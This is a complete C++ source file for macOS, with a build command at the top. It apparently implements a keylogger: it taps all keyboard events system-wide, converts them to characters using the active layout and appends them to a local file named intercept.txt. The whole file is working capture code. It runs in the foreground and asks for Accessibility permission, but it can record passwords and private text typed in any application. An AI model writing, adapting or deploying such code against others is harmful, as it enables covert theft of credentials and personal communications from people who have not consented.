// build: clang++ -std=c++17 -framework ApplicationServices -framework Carbon -o intercept intercept.cpp
#include <ApplicationServices/ApplicationServices.h>
#include <Carbon/Carbon.h>
#include <fstream>
#include <iostream>
#include <csignal>
#include <cstdlib>

static std::ofstream out;
static CFMachPortRef eventTap = nullptr;
static CFRunLoopRef runLoop = nullptr;

// Callback invoked for every keyboard event system-wide
static CGEventRef eventCallback(CGEventTapProxy proxy,
                                CGEventType type,
                                CGEventRef event,
                                void *userInfo)
{
    if (type == kCGEventKeyDown || type == kCGEventKeyUp)
    {
        CGKeyCode keycode = (CGKeyCode)CGEventGetIntegerValueField(
            event, kCGKeyboardEventKeycode);

        // Convert keycode -> character (respects current layout)
        UniChar chars[4] = {0};
        UniCharCount len = 0;
        TISInputSourceRef src = TISCopyCurrentKeyboardLayoutInputSource();
        if (src)
        {
            CFDataRef layoutData = (CFDataRef)TISGetInputSourceProperty(
                src, kTISPropertyUnicodeKeyLayoutData);
            if (layoutData)
            {
                const UCKeyboardLayout *layout =
                    (const UCKeyboardLayout *)CFDataGetBytePtr(layoutData);
                UInt32 deadKeyState = 0;
                UCKeyTranslate(layout, keycode,
                               type == kCGEventKeyDown ? kUCKeyActionDown
                                                       : kUCKeyActionUp,
                               0, LMGetKbdType(), 0,
                               &deadKeyState, 4, &len, chars);
            }
            CFRelease(src);
        }

        if (type == kCGEventKeyUp)
        {
            if (len > 0)
            {
                char buf[8] = {0};
                CFStringRef s = CFStringCreateWithCharacters(nullptr, chars, len);
                CFStringGetCString(s, buf, sizeof(buf), kCFStringEncodingUTF8);
                CFRelease(s);
                out << buf;
                out.flush();
            }
        }
    }
    return event; // pass event through unchanged
}

static void signalHandler(int)
{
    if (runLoop)
        CFRunLoopStop(runLoop);
}

int main()
{
    out.open("intercept.txt", std::ios::out);
    if (!out.is_open())
    {
        std::cerr << "Cannot open intercept.txt\n";
        return 1;
    }
    out << "Intercepted keyboard:\n\n";
    out.flush();

    // Mask: what event types we want to tap
    CGEventMask mask = CGEventMaskBit(kCGEventKeyDown) | CGEventMaskBit(kCGEventKeyUp);

    // Create a passive (listen-only) tap so we don't block input
    eventTap = CGEventTapCreate(kCGSessionEventTap,
                                kCGHeadInsertEventTap,
                                kCGEventTapOptionListenOnly,
                                mask,
                                eventCallback,
                                nullptr);

    if (!eventTap)
    {
        std::cerr << "Failed to create event tap.\n"
                  << "Grant Accessibility permission to this binary in:\n"
                  << "  System Settings > Privacy & Security > Accessibility\n";
        return 1;
    }

    CFRunLoopSourceRef source =
        CFMachPortCreateRunLoopSource(kCFAllocatorDefault, eventTap, 0);
    runLoop = CFRunLoopGetCurrent();
    CFRunLoopAddSource(runLoop, source, kCFRunLoopCommonModes);
    CGEventTapEnable(eventTap, true);

    std::signal(SIGINT, signalHandler);
    std::signal(SIGTERM, signalHandler);

    std::cout << "Intercepting keyboard. Press Ctrl+C to stop.\n";
    CFRunLoopRun();

    out << "\n\nEnd Intercept\n";
    out.close();
    CFRelease(source);
    CFRelease(eventTap);
    std::cout << "Done.\n";
    return 0;
}